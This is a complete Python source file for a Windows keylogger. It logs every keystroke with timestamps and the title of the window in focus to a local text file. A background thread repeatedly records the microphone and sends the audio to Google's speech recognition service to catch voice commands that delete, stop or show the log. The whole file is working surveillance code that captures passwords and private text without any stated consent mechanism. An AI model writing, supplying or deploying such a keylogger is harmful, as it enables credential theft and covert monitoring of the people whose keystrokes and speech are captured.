from pynput import keyboard
from datetime import datetime
import win32gui
import speech_recognition as sr
import threading
import os
import subprocess
import sounddevice as sd
import numpy as np

# --- Config ---
LOG_FILE = "keylog.txt"

class Keylogger:
    def __init__(self, log_file):
        self.log_file = log_file
        self.buffer = []
        self.listener = None

    def get_active_window(self):
        window = win32gui.GetForegroundWindow()
        return win32gui.GetWindowText(window)

    def write_log(self, text):
        if not text.strip():
            return
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        window = self.get_active_window()
        with open(self.log_file, "a", encoding="utf-8") as f:
            f.write(f"[{timestamp}] [{window}] {text}\n")

    def flush_buffer(self):
        if self.buffer:
            self.write_log("".join(self.buffer))
            self.buffer = []

    def on_press(self, key):
        try:
            self.buffer.append(key.char)
        except AttributeError:
            if key == keyboard.Key.space:
                self.write_log("".join(self.buffer))
                self.buffer = []
            elif key == keyboard.Key.enter:
                self.write_log("".join(self.buffer) + " [ENTER]")
                self.buffer = []
            elif key == keyboard.Key.backspace:
                self.buffer = self.buffer[:-1]
            else:
                self.flush_buffer()
                self.write_log(f"[{key}]")

    def voice_listener(self):
        recognizer = sr.Recognizer()
        print("Voice commands active... (delete log / stop keylogger / show log)")
        while True:
            try:
                duration = 4
                sample_rate = 16000
                audio_data = sd.rec(int(duration * sample_rate), samplerate=sample_rate, channels=1, dtype='int16')
                sd.wait()
                audio_bytes = audio_data.tobytes()
                audio = sr.AudioData(audio_bytes, sample_rate, 2)
                command = recognizer.recognize_google(audio).lower()
                print(f"Heard: {command}")

                if "delete log" in command:
                    if os.path.exists(self.log_file):
                        os.remove(self.log_file)
                        print("Log deleted.")
                    else:
                        print("No log file found.")

                elif "stop keylogger" in command:
                    print("Stopping keylogger...")
                    self.flush_buffer()
                    os._exit(0)

                elif "show log" in command:
                    if os.path.exists(self.log_file):
                        subprocess.Popen(["notepad", self.log_file])
                    else:
                        print("No log file found.")

            except sr.UnknownValueError:
                pass
            except sr.RequestError:
                print("Mic error.")
            except Exception:
                pass

    def start(self):
        print("Keylogger running...")
        voice_thread = threading.Thread(target=self.voice_listener, daemon=True)
        voice_thread.start()
        with keyboard.Listener(on_press=self.on_press) as listener:
            self.listener = listener
            listener.join()

# --- Run ---
if __name__ == "__main__":
    keylogger = Keylogger(LOG_FILE)
    keylogger.start()